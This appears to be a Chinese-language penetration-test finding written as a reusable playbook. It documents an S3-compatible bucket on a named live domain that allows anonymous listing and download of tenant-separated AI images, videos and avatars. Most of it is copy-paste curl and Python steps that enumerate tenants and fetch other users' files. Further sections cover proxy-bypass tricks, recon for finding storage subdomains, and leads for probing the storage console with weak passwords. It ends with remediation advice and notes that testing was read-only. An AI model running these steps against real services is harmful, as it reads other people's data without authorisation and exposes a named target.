# S3 兼容对象存储桶：匿名 ListBucket + 任意对象匿名下载（跨租户媒体资产暴露）

## 一、结论

`https://storage.<主域>/<桶名>` 这一「存储子域 + 站点域名当桶名」的 S3 兼容端点，
其桶策略对匿名主体同时放开了 `s3:ListBucket` 与 `s3:GetObject`：

| 层 | 请求 | 结果 |
|---|---|---|
| 桶级 | `GET /<桶名>?list-type=2` | `HTTP/2 200` + `application/xml` + `ListBucketResult`，`KeyCount=85`、`IsTruncated=false`，`<Size>` 合计 181,588,739 B（≈173 MiB） |
| 目录视图 | `+ &delimiter=/` | 顶层前缀 `ai-images/ ai-videos/ avatar/ images/ post/ router/ sub2images/` 全暴露 |
| 对象级 | `GET /<桶名>/<Key>`（无任何凭据） | `200` + 正文即原文件，字节数与列举里的 `<Size>` 完全一致 |

本次实例：`storage.hctopup.com` → 桶名 `chat.hctopup.com`，桶内为 AI 生成图片/视频与用户头像，
并按租户分目录（`ai-images/1|6|14|16|26|27/`、`images/<租户名>/`），即**跨租户/跨用户命名空间可完整枚举并读取**。
未发现配置、备份、订单或兑换凭证类对象，故定 medium：属访问控制缺陷（跨租户媒体资产暴露），不构成业务闭环。

## 二、前置条件

1. 目标存在独立存储子域（`storage.*` / `oss.*` / `s3.*` / `cdn-*` / `*-bucket.*`），且形如
   `https://storage.<主域>/<桶名>` 的 path-style 端点可访问；或已知 `<桶名>.s3.<region>.amazonaws.com`。
2. 无需账号 / Cookie / Authorization / AK-SK / 签名 URL。
3. **必须直连**：`curl --noproxy '*'`（python：`Session().trust_env=False`）。
   走本机/平台代理会得到 403/502/000，是本类探测最高频的假阴性来源。
4. 全程只读：只发 `list-type=2` 与 `GET`。**不要** PUT / DELETE / 改 ACL / 改桶策略
   （匿名写与匿名列举是两个独立配置项，不能顺手验证）。

## 三、入口怎么找到的（可复用套路）

存储子域本身通常不列在主页导航里，优先从**同源兄弟子域的匿名接口**里捞外链：
本例在 `router.hctopup.com` 的匿名 `/api/status`（200 / 11264B）响应中，`logo` 字段直接给出
`https://storage.hctopup.com/chat.hctopup.com/router/hcai-logo.png` —— 由此同时拿到存储域名、桶名和第一个真实 Key。
其它常见来源：页面 `img src` / `video src`、上传接口回显 URL、前端 bundle 里的 `*_bucket` / `*_endpoint` 常量、
证书 SAN、子域爆破结果中的 `storage|oss|s3|bucket|img|file` 前缀。

## 四、复现步骤（可直接粘）

```bash
S=https://storage.<主域>        # 本例 https://storage.hctopup.com
B=<桶名>                        # 本例 chat.hctopup.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ── Step 0：先确认端点性质（区分真 S3 / SPA 回落 / 控制台跳转）
curl -sS -o /dev/null --noproxy '*' -m 20 -A "$UA" -w 'http=%{http_code} redirect=%{redirect_url}\n' "$S/?list-type=2"
#   本例：307 → https://console.storage.hctopup.com/  ⇒ S3 兼容（MinIO 系）控制台存在

# ── Step 1：主判据 —— 匿名列举
curl -sS --noproxy '*' -m 25 -A "$UA" -o list.xml \
  -w 'http=%{http_code} size=%{size_download} ct=%{content_type}\n' "$S/$B?list-type=2"
#   命中：200 / application/xml / 正文含
#   <ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/"><Name><桶名></Name>
#     <KeyCount>85</KeyCount><IsTruncated>false</IsTruncated><Contents><Key>...</Key><Size>...</Size>
#   未命中：403 + <Error><Code>AccessDenied</Code>  ⇒ 桶私有，收手

# ── Step 2：顶层目录视图（比全量翻页快，先看结构）
curl -sS --noproxy '*' -m 25 -A "$UA" "$S/$B?list-type=2&delimiter=/" -o top.xml
grep -o '<Prefix>[^<]*</Prefix>' top.xml
#   本例得到 ai-images/ ai-videos/ avatar/ images/ post/ router/ sub2images/

# ── Step 3：按前缀下钻，识别租户/用户分区（判断是否跨命名空间）
for p in ai-images/ images/ avatar/ post/; do
  echo "== $p"
  curl -sS --noproxy '*' -A "$UA" "$S/$B?list-type=2&delimiter=/&prefix=$p&max-keys=1000" \
    | grep -oE '<Prefix>[^<]*|<Key>[^<]*' | head -20
done
#   本例 ai-images/ 下出现 1/ 6/ 14/ 16/ 26/ 27/（按租户号）
#        images/   下出现 lumocored/ uat_9b083159/ uatimage05832869/ veyn/（按租户名）

# ── Step 4：对象级匿名读（拿他人 Key 实取，证明不只是列名）
K=$(grep -o '<Key>[^<]*</Key>' list.xml | sed 's/<[^>]*>//g' | grep '^ai-images/14/' | head -1)
curl -sS --noproxy '*' -m 30 -A "$UA" -o out.bin \
  -w 'http=%{http_code} size=%{size_download} ct=%{content_type}\n' "$S/$B/$K"
file out.bin      # 本例 200 / 934381B / image/png，file: PNG image data 1666x944

# ── Step 5：负控（必做，排除 catch-all 假阳性）
curl -sS -o /dev/null --noproxy '*' -m 20 -A "$UA" -w 'rand_bucket=%{http_code} %{size_download}\n' \
  "$S/zzzz-no-such-bucket?list-type=2"                      # 本例 403 AccessDenied
curl -sS -o /dev/null --noproxy '*' -m 20 -A "$UA" -w 'rand_key=%{http_code} %{size_download}\n' \
  "$S/$B/avatar/zzzz-not-exist-<随机串>.png"                 # 本例 404

# ── Step 6：影响边界统计（只统计，不批量下载）
python3 - <<'EOF'
import re,collections
x=open('list.xml',encoding='utf-8').read()
k=re.findall(r'<Key>(.*?)</Key>',x); s=[int(v) for v in re.findall(r'<Size>(\d+)</Size>',x)]
print('keys',len(k),'bytes',sum(s))
print('top',collections.Counter(i.split('/')[0] for i in k))
print('sensitive_ext',len(re.findall(r'\.(?:env|json|log|sql|bak|zip|yml|pem|key|csv)</Key>',x)))
EOF
```

## 五、判据表

| 观测 | 含义 |
|---|---|
| `200` + `application/xml` + `<ListBucketResult>` + `<Name>` 等于桶名 | **桶级匿名列举成立（主判据）** |
| `<KeyCount>` / `<IsTruncated>` / `<NextContinuationToken>` | 规模与是否需翻页继续枚举 |
| 顶层 `CommonPrefixes/<Prefix>` 含按租户号/租户名的目录 | 跨用户命名空间可枚举（影响面升级点） |
| `GET /<Key>` → `200`，字节数 == 列举里的 `<Size>`，`content-type` 与 `file(1)` 识别一致 | **对象级匿名读成立**（可实际取走，不只是列名） |
| `403` + `<Error><Code>AccessDenied</Code>` | 桶私有，收手 |
| 随机桶 `403` / 随机 Key `404` | 排除 catch-all，200 是真实权限 |
| `200` 但正文是 HTML / SPA 首页 | 反代回落，**假阳性**，立即放弃 |
| 根路径 `307` → `console.<storage 域>` | 该存储为 MinIO 系（有管理控制台，可另行评估） |
| 响应头有 `x-amz-request-id` / `x-amz-id-2` / `x-ratelimit-limit` | 确为 S3 兼容服务端应答（本例 `server: cloudflare` 为前置） |

## 六、失败时的常见原因

1. **403 且报文像 CDN** → 没绕代理。检查 `--noproxy '*'`、`HTTP(S)_PROXY` / `ALL_PROXY` 环境变量、
   `requests` 是否 `trust_env=False`。有 Cloudflare 前置的目标尤其敏感。
2. **200 但正文是 HTML** → SPA 或反代回落，不是桶可列；必须校验 `<ListBucketResult>` 与 `<Name>` 逐字匹配。
3. **403 但错误体是 `<Code>NoSuchBucket</Code>`** → 桶名/子域对应关系不对；改用
   `https://<桶名>.s3.<region>.amazonaws.com/?list-type=2` 或 `https://s3.<region>.amazonaws.com/<桶名>?list-type=2` 再试。
4. **能列不能读 / 能读不能列** → 两层是独立配置。只放开 GetObject 时用已知 Key 直取；
   只放开 ListBucket 时用列举拿 Key 但下载会 403 —— 不要因为下载 403 就否定列举成立。
5. **`list-type=2` 被拒但 `/?prefix=` 有回包** → 老式 ListObjects(v1) 端点，判据同样看 `<ListBucketResult>`。
6. **翻页 400** → `continuation-token` 必须 URL 编码，且每页重新从上页响应取，不能复用。
7. **429 / 5xx** → 边缘限速；页间隔 ≥1s，不要并发；本例响应头带 `x-ratelimit-limit: 479`。
8. **以为是"这家所有桶都公开"** → 必须做随机桶负控（本例 403）+ 随机 Key 负控（本例 404）。

## 七、影响面与后续方向（按性价比）

1. **跨租户媒体外带**：按 `ai-images/<租户号>/` `images/<租户名>/` 分区可直接定位并下载他人 AI 生成内容与头像，
   构成用户数据越权读取（本条实际只抽 1 张 AI 图 934KB + 1 张头像 1.38MB 作证据，未批量取）。
2. **Key 命名规律侦察**：`img_<时间戳base36>_<随机>-1.png`、`media-output-<md5>.png`、`vid_<...>.mp4`
   这类命名可推断业务线（AI 绘图/AI 视频/UAT 环境），并定位 `uat*` 租户 → 预发环境资产入口。
3. **敏感后缀挑拣**：用 `prefix=` 定向搜 `.env/.json/.log/.sql/.bak/.zip/.yml/.pem/.key/.csv`；
   本例 0 命中（全为媒体），故严重度压在 medium —— **发现这类桶时先做这步再定级**，不要一律报 high。
4. **写入面（未验证）**：同一桶若 GET 放开，PUT 未必放开，属独立配置；本轮**未做任何写操作**。
5. **控制台面**：根路径 307 到 `console.<storage 域>`，可另按对象存储控制台弱口令/未授权方向评估（不属本条）。

## 八、修复建议（给防守方）

1. 桶 ACL 设 private，开启等价于 S3 Block Public Access 的四个开关。
2. 桶策略显式拒绝匿名 principal 的 `s3:ListBucket`；对外分发只对**具体前缀**放开 `s3:GetObject`，绝不放 ListBucket。
3. 用户上传物走私有存储 + 短时效预签名 URL，不要在存储子域上长期裸奔。
4. 存储子域与业务域名解耦，避免桶名直接等于 `chat.<主域>` 这类可猜命名。
5. 打开访问日志，监控高频 `ListObjectsV2` 与批量 `GetObject`。

## 九、验证边界（如实记录）

- 只读：仅 `list-type=2`、`delimiter=/`、`GET`；无 PUT / DELETE / ACL / 桶策略变更。
- 列举为单页全量（`KeyCount=85`、`IsTruncated=false`），无翻页。
- 下载只取 2 个对象作证据（AI 图 934,381B / 头像 1,380,358B），未批量外带。
- 桶内全部 85 个对象为 AI 图/视频与头像等媒体（最大 `ai-videos/1/vid_b3msiytj1gryy.mp4` 7,699,321B），
  按敏感后缀过滤 0 命中，未发现配置/备份/订单/兑换凭证 ⇒ 本条不构成获卡链路。
- 未使用桶内任何对象做二次动作，未传播。